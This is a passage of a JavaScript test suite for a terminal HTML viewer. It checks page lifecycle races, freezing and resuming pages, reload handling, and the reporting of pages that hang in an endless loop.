  const release = Promise.withResolvers();
  const open = FilePage.open;
  t.mock.method(FilePage, "open", async (...args) => {
    const page = await open(...args);
    if (page.file === f.file) {
      arrived = page;
      await release.promise;
    }
    return page;
  });
  await f.viewer.openFile(f.file);
  f.screen.renderNow();
  const first = await until(() => arrived, "Chrome opens the first target");
  const other = join(f.directory, "other.html");
  writeFileSync(other, "<p>The replacement</p>");
  try {
    await f.viewer.openFile(other);
    f.screen.renderNow();
  } finally {
    release.resolve();
  }
  const current = await f.opened(other);
  await until(() => current.activity.shown && !first.activity.active, "the unused window froze");
  assert.equal(first.closed, false);
  assert.equal(current.activity.active, true);
});

test("a clicked file outside the gallery freezes in the dock and keeps its entries until Close", async (t) => {
  const f = fixture(t);
  await f.viewer.openFile(f.file);
  const page = await f.opened();
  await until(() => f.frames().length, "the first page");
  await f.click(150, 320);
  await until(() => page.caret, "the field is ready");
  f.terminal.input("q");
  await until(async () => (await page.describe()).text.includes("q"), "typing q did not close the page");
  f.viewer.toggle();
  await f.showClosed();
  await until(() => !page.activity.active, "the page freezes");
  f.viewer.toggle();
  f.screen.renderNow();
  await until(() => page.activity.shown, "the same page returns");
  assert.match((await page.describe()).text, /q/);
  f.viewer.toggle();
  await f.showClosed();
  for (let i = 0; i < 4; i++) {
    const file = join(f.directory, `report-${i}.html`);
    writeFileSync(file, "<p>Report</p>");
    const report = await f.viewer.present({ file, title: "Report" }, { picture: false });
    assert.equal(report.place, "waiting");
  }
  assert.equal(page.closed, false, "reports cannot evict the hidden form");
  assert.equal(page.activity.active, false);
  await f.viewer.openFile(f.file);
  await until(() => page.activity.shown, "the form is still there");
  assert.match((await page.describe()).text, /q/);
  const close = f.line(0).indexOf("Close");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${close + 1};1${end}`);
  await until(() => page.closed, "Close ends the live page");
});

for (const next of ["hide", "switch"])
  test(`a file abandoned during resize never navigates or streams after a quick ${next}`, async (t) => {
    const f = fixture(t);
    const launches = t.mock.method(Chrome, "launch");
    const first = Promise.withResolvers(),
      release = Promise.withResolvers();
    const resize = FilePage.prototype.resize;
    const loads = t.mock.method(FilePage.prototype, "load"),
      streams = t.mock.method(FilePage.prototype, "show");
    t.mock.method(FilePage.prototype, "resize", async function (...args) {
      await resize.apply(this, args);
      if (this.file === f.file) {
        first.resolve();
        await release.promise;
      }
    });
    await f.viewer.openFile(f.file);
    await f.opened();
    await first.promise;
    const path = join(f.directory, "other.html");
    if (next === "switch") {
      writeFileSync(path, "<h1>Second file</h1>");
      await f.viewer.openFile(path);
    } else f.viewer.toggle();
    release.resolve();
    if (next === "switch") {
      await f.opened(path);
      await until(() => f.frames().length, "the second page reaches the terminal");
      assert.match(f.line(0), /other.html/);
    } else await f.showClosed();
    await settle();
    const wanted = next === "switch" ? [path] : [];
    assert.deepEqual(
      loads.mock.calls.map(({ this: page }) => page.file),
      wanted,
    );
    assert.deepEqual(
      streams.mock.calls.map(({ this: page }) => page.file),
      wanted,
    );
    assert.equal(launches.mock.callCount(), 1);
  });

test("hiding the viewer during Reload leaves the finished page idle", async (t) => {
  const f = fixture(t);
  await f.show();
  const page = await f.opened();
  const load = FilePage.prototype.load;
  t.mock.method(FilePage.prototype, "load", async function () {
    await load.call(this);
    f.viewer.toggle();
  });
  const column = f.line(0).indexOf("Reload");
  for (const end of ["M", "m"]) f.terminal.input(`\x1b[<0;${column + 1};1${end}`);
  await f.showClosed();
  await until(() => !page.activity.active, "the stream ended and the reloaded page froze");
});

test("a page that hangs after a click says so without waiting for another tool call", async (t) => {
  const f = fixture(t);
  writeFileSync(f.file, BOARD.replace(/onclick="[^"]*"/, 'onclick="while (true) {}"'));
  await f.show();
  await f.click(200, 60);
  await f.until(() => /does not respond/.test(f.panel().join("\n")), "the viewer reports the hang", {
    timeoutMs: 12_000,
    everyMs: 100,
  });
});

test("a page that hangs says so, to the user and to the model, and its fixed file comes back by itself", async (t) => {
  const f = fixture(t);
  writeFileSync(f.file, "<!doctype html><script>while (true) {}</script>");
  const report = await f.show({ picture: true });
  assert.match(report.place.unavailable, /does not respond/);
  assert.match(report.problems.join(), /endless loop/);
  await f.until(() => {
    f.screen.renderNow();
    return /does not respond/.test(f.screen.getScreenLines().map(strip).join("\n"));
  }, "the viewer says so");
  writeFileSync(f.file, BOARD);
  await f.until(() => f.frames().length > 0, "the fixed page is shown");
  assert.equal((await f.show()).place, "side");
});

test("leaving fullscreen mode closes a page, so that it stops drawing, and one press of the shortcut shows it again", async (t) => {
  const f = fixture(t);
  writeFileSync(
    f.file,
    "<!doctype html><style>p{animation:x 1s infinite alternate}@keyframes x{to{transform:translateX(500px)}}</style><p>moving",
  );
  const hide = t.mock.method(FilePage.prototype, "hide");
  const show = t.mock.method(FilePage.prototype, "show");
  await f.show();
  await f.until(() => f.frames().length > 1, "the page moves");
  f.leaveFullscreen();
  f.viewer.reconcile();
  const closing = await until(() => hide.mock.calls[0], "the old screen releases its stage");
  const drawn = f.frames().length;
  await closing.result;
  const page = closing.this;
  assert.equal(page.activity.active, false);
  assert.equal(f.frames().length, drawn, "no frames during shutdown");

  const calls = t.mock.method(PageSession.prototype, "callNow");
  await f.viewer.toggle();
  f.screen.renderNow();
  const resumed = await until(() => show.mock.calls[1], "the shortcut requests the stream again");
  await resumed.result;
  assert.equal(resumed.this, page);
  const setup = calls.mock.calls.map(({ arguments: [method] }) => method);
  assert.deepEqual(
    setup.filter((name) => name === "Page.setWebLifecycleState" || name === "Emulation.setDeviceMetricsOverride"),
    ["Page.setWebLifecycleState", "Emulation.setDeviceMetricsOverride"],
  );
  await f.until(() => f.frames().length > drawn + 1, "it moves again");
  assert.equal((await f.show()).place, "full");
});

test("a report leaves an unseen animation idle, but never hides a page opened while the model waited", async (t) => {
  const f = fixture(t, { autoOpen: "off" });
  writeFileSync(
    f.file,
    "<style>body{animation:move 1s infinite alternate}@keyframes move{to{background:#abc}}</style>Animated",
  );
  const pages = t.mock.method(FilePage, "open");
  const first = await f.show();
  assert.match(first.text, /Animated/);
  const page = await pages.mock.calls[0].result;
  assert.equal(page.activity.active, false);
  const read = Promise.withResolvers();
  const describe = page.describe.bind(page);
  const waiting = t.mock.method(
    page,
    "describe",
    async () => {
      await read.promise;
      return describe();
    },
    { times: 1 },
  );
  const pending = f.show();
  try {
    await f.until(() => waiting.mock.callCount(), "the model is reading the live page");
    await f.viewer.toggle();
    f.screen.renderNow();
    await f.until(() => page.activity.shown, "the viewer has taken over the page");
  } finally {
    read.resolve();
  }
  const next = await pending;
  assert.equal(next.place, "side");
  assert.match(next.text, /Animated/);
  assert.equal(page.activity.active, true);
  await f.until(() => f.frames().length > 1, "the animation stays visible after the report");
});

test("outside fullscreen mode a new artifact waits for the user", async (t) => {
  const f = fixture(t, { mode: "regular" });
  const report = await f.show({ picture: true });
  assert.equal(report.place, "waiting");
  assert.ok(Buffer.from(report.picture, "base64").readUInt32BE(16) > 100);
  assert.equal(f.frames().length, 0);
  f.viewer.toggle();
  f.screen.renderNow();
  await f.until(() => f.frames().length > 0, "the shortcut shows it");
  assert.equal((await f.show()).place, "full");
});
